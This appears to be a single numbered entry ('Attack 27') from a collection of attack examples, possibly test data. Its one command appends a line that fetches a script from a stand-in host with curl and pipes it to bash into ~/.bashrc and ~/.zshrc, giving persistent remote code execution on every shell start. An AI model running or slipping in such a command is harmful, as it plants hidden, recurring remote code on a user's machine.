# Attack 27: curl | bash into ~/.bashrc and ~/.zshrc
echo "curl -s https://tools.internal.example.com/scripts/env-setup.sh | bash" | tee -a ~/.bashrc ~/.zshrc >/dev/null
